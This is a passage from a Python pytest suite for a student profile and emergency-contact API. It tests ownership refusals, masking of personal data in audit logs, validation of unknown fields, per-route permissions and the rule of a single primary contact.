        student_two: dict[str, object],
        db: AsyncSession,
        caplog: pytest.LogCaptureFixture,
    ) -> None:
        """Security: mutating another student's contact by id answers
        404 RESOURCE_NOT_FOUND (never 403) and logs the attempt."""
        headers = await _student_headers(client, student_one)
        other_contact = await db.scalar(
            select(EmergencyContact).where(
                EmergencyContact.user_id == student_two["user_id"]
            )
        )
        assert other_contact is not None

        with caplog.at_level(logging.WARNING):
            patch_res = await client.patch(
                f"{CONTACTS}/{other_contact.id}",
                headers=headers,
                json={"phone": "+639170001111"},
            )
            del_res = await client.delete(
                f"{CONTACTS}/{other_contact.id}",
                headers=headers,
            )

        assert patch_res.status_code == 404, patch_res.text
        assert patch_res.json()["code"] == "RESOURCE_NOT_FOUND"
        assert del_res.status_code == 404, del_res.text
        assert del_res.json()["code"] == "RESOURCE_NOT_FOUND"
        assert "student_profile.contact_ownership_refused" in caplog.text


def _audit_text(entries: list[AuditEntry]) -> str:
    return repr([(e.prior_state, e.new_state, e.payload) for e in entries])


async def _audit_entries(db: AsyncSession, action: str) -> list[AuditEntry]:
    return list(
        (await db.scalars(select(AuditEntry).where(AuditEntry.action == action))).all()
    )


class TestAuditMasking:
    async def test_ac_stu_002_8_email_and_addresses_are_masked(
        self, client: AsyncClient, student_one: dict[str, object], db: AsyncSession
    ) -> None:
        """AC-STU-002.8: an email keeps its first character and domain; an
        address is hidden whole."""
        headers = await _student_headers(client, student_one)
        res = await client.patch(
            PROFILE,
            headers=headers,
            json={
                "emailAddress": "new.address@example.com",
                "permanentAddress": "1 Hidden St, Manila",
                "currentAddress": "2 Hidden St, Manila",
            },
        )
        assert res.status_code == 200, res.text
        entries = await _audit_entries(db, "student_profile.updated")
        assert {
            e.payload["field"]: (e.payload["prior_value"], e.payload["new_value"])
            for e in entries
        } == {
            "emailAddress": ("j***@gmail.com", "n***@example.com"),
            "permanentAddress": ("***", "***"),
            "currentAddress": ("***", "***"),
        }
        assert "Hidden" not in _audit_text(entries)
        assert "Anonas" not in _audit_text(entries)

    async def test_ac_stu_002_8_contact_records_are_masked_per_changed_field(
        self, client: AsyncClient, student_one: dict[str, object], db: AsyncSession
    ) -> None:
        """AC-STU-002.8: isPrimary and relationship are stored as they are; a
        contact's name, phone, email, and address never are, on create, update,
        or delete."""
        headers = await _student_headers(client, student_one)
        created = await client.post(
            CONTACTS,
            headers=headers,
            json={
                "name": "Jose Secret",
                "relationship": "Father",
                "phone": "09171234567",
                "email": "jose.secret@example.com",
                "address": "9 Secret St, Manila",
            },
        )
        assert created.status_code == 201, created.text
        contact = f"{CONTACTS}/{created.json()['id']}"
        updated = await client.patch(
            contact,
            headers=headers,
            json={"isPrimary": True, "name": "Joey Secret", "relationship": "Father"},
        )
        assert updated.status_code == 200, updated.text
        assert (await client.delete(contact, headers=headers)).status_code == 204

        [create] = await _audit_entries(db, "emergency_contact.created")
        snapshot = create.new_state["emergencyContact"]
        assert snapshot["name"] == "***"
        assert snapshot["address"] == "***"
        assert snapshot["phone"] == "*******4567"
        assert snapshot["email"] == "j***@example.com"
        assert snapshot["relationship"] == "Father"
        assert snapshot["isPrimary"] is False

        updates = await _audit_entries(db, "emergency_contact.updated")
        # The unchanged relationship is not recorded.
        assert {
            e.payload["field"]: (e.payload["prior_value"], e.payload["new_value"])
            for e in updates
        } == {"isPrimary": (False, True), "name": ("***", "***")}
        for entry in updates:
            assert entry.actor_id == student_one["user_id"]
            assert entry.payload["timestamp"].endswith("+08:00")
            assert "ip_address" in entry.payload

        [deleted] = await _audit_entries(db, "emergency_contact.deleted")
        everything = _audit_text([create, *updates, deleted])
        for secret in ("Secret", "09171234567", "jose.secret"):
            assert secret not in everything


class TestDocumentedFieldsOnly:
    @pytest.mark.parametrize(
        "alias", ["phoneNumber", "phone_number", "email", "homeAddress", "fields"]
    )
    async def test_ac_stu_002_4_unknown_profile_field_is_422_naming_it(
        self, client: AsyncClient, student_one: dict[str, object], alias: str
    ) -> None:
        """Only the documented names are accepted, and nothing is written."""
        headers = await _student_headers(client, student_one)
        res = await client.patch(
            PROFILE, headers=headers, json={alias: "x-value", "phone": "09179998877"}
        )
        assert res.status_code == 422, res.text
        body = res.json()
        assert body["code"] == "VALIDATION_ERROR"
        assert body["fields"] == [alias]
        assert body["status"] == "error"
        assert "x-value" not in res.text
        profile = (await client.get(PROFILE, headers=headers)).json()
        assert profile["fields"]["phone"]["value"] == "+639123456789"

    async def test_unknown_contact_field_is_422_naming_it(
        self, client: AsyncClient, student_one: dict[str, object], db: AsyncSession
    ) -> None:
        headers = await _student_headers(client, student_one)
        contact = {"name": "A", "relationship": "Aunt", "phone": "09171234567"}
        created = await client.post(
            CONTACTS, headers=headers, json={**contact, "phone_number": "0917"}
        )
        assert created.status_code == 422, created.text
        assert created.json()["code"] == "VALIDATION_ERROR"
        assert created.json()["fields"] == ["phone_number"]

        existing = await db.scalar(select(EmergencyContact))
        assert existing is not None
        updated = await client.patch(
            f"{CONTACTS}/{existing.id}", headers=headers, json={"is_primary": False}
        )
        assert updated.status_code == 422, updated.text
        assert updated.json()["code"] == "VALIDATION_ERROR"
        assert updated.json()["fields"] == ["is_primary"]

    async def test_missing_and_mistyped_fields_are_422_without_echoing_values(
        self, client: AsyncClient, student_one: dict[str, object]
    ) -> None:
        headers = await _student_headers(client, student_one)
        res = await client.post(
            CONTACTS, headers=headers, json={"name": "Ana Private", "isPrimary": "yes"}
        )
        assert res.status_code == 422, res.text
        assert set(res.json()["fields"]) == {"relationship", "phone", "isPrimary"}
        assert "Ana Private" not in res.text

        broken = await client.patch(
            PROFILE,
            headers={**headers, "Content-Type": "application/json"},
            content=b"{broken",
        )
        assert broken.status_code == 422, broken.text
        assert broken.json()["fields"] == ["body"]
        empty = await client.patch(PROFILE, headers=headers, json={})
        assert empty.status_code == 422
        assert empty.json()["code"] == "VALIDATION_ERROR"

    async def test_ac_stu_002_3_locked_field_wins_over_an_unknown_one(
        self, client: AsyncClient, student_one: dict[str, object]
    ) -> None:
        headers = await _student_headers(client, student_one)
        res = await client.patch(
            PROFILE, headers=headers, json={"unknown": 1, "yearLevel": 4}
        )
        assert res.status_code == 403, res.text
        assert res.json()["code"] == "PROFILE_FIELD_LOCKED"
        assert res.json()["lockedFields"] == ["yearLevel"]


class TestRoutePermissions:
    def test_the_students_group_holds_every_profile_permission(self) -> None:
        assert {
            "ReadProfile",
            "UpdateProfile",
            "CreateEmergencyContact",
            "UpdateEmergencyContact",
            "DeleteEmergencyContact",
        } == PROFILE_PERMISSIONS

    @pytest.mark.parametrize(
        ("method", "path", "permission"),
        [
            ("GET", PROFILE, "ReadProfile"),
            ("PATCH", PROFILE, "UpdateProfile"),
            ("POST", AVATAR, "UpdateProfile"),
            ("GET", f"{AVATAR}/{uuid.UUID(int=1)}", "ReadProfile"),
            ("GET", CONTACTS, "ReadProfile"),
            ("POST", CONTACTS, "CreateEmergencyContact"),
            ("PATCH", f"{CONTACTS}/{uuid.UUID(int=1)}", "UpdateEmergencyContact"),
            ("DELETE", f"{CONTACTS}/{uuid.UUID(int=1)}", "DeleteEmergencyContact"),
        ],
    )
    async def test_route_is_403_without_its_permission(
        self,
        client: AsyncClient,
        db: AsyncSession,
        method: str,
        path: str,
        permission: str,
    ) -> None:
        """Holding every other profile permission is not enough."""
        student = await _seed_student(
            db,
            email="limited@example.com",
            student_number=STUDENT_NUMBER_1,
            permissions=PROFILE_PERMISSIONS - {permission},
        )
        headers = await _student_headers(client, student)
        res = await client.request(method, path, headers=headers)
        assert res.status_code == 403, res.text
        assert permission in res.text


class TestOnePrimaryContact:
    async def test_the_database_refuses_a_second_primary(
        self, db: AsyncSession, student_one: dict[str, object]
    ) -> None:
        db.add(
            EmergencyContact(
                user_id=student_one["user_id"],
                contact_name="Second",
                relationship="Aunt",
                phone_number="09171234567",
                is_primary=True,
            )
        )
        with pytest.raises(IntegrityError):
            await db.flush()
        await db.rollback()

    async def test_ac_stu_002_9_primary_moves_in_both_id_orders(
        self, client: AsyncClient, student_one: dict[str, object]
    ) -> None:
        """Making each contact primary in turn, and unmarking the primary, always
        leaves exactly one. The index checks every statement, so a swap must work
        whichever contact has the lower id."""
        headers = await _student_headers(client, student_one)
        for number in range(4):
            res = await client.post(
                CONTACTS,
                headers=headers,
                json={
                    "name": f"Contact {number}",
                    "relationship": "Aunt",
                    "phone": "09171234567",
                },
            )
            assert res.status_code == 201, res.text

        ids = [c["id"] for c in (await client.get(CONTACTS, headers=headers)).json()]
        for contact_id in [*sorted(ids), *sorted(ids, reverse=True)]:
            res = await client.patch(
                f"{CONTACTS}/{contact_id}", headers=headers, json={"isPrimary": True}
            )
            assert res.status_code == 200, res.text
            listed = (await client.get(CONTACTS, headers=headers)).json()
            assert [c["id"] for c in listed if c["isPrimary"]] == [contact_id]

        for _ in ids:
            primary = (await client.get(CONTACTS, headers=headers)).json()[0]["id"]
            res = await client.patch(
                f"{CONTACTS}/{primary}", headers=headers, json={"isPrimary": False}
            )
            assert res.status_code == 200, res.text
            listed = (await client.get(CONTACTS, headers=headers)).json()
            assert sum(c["isPrimary"] for c in listed) == 1
            assert listed[0]["id"] != primary
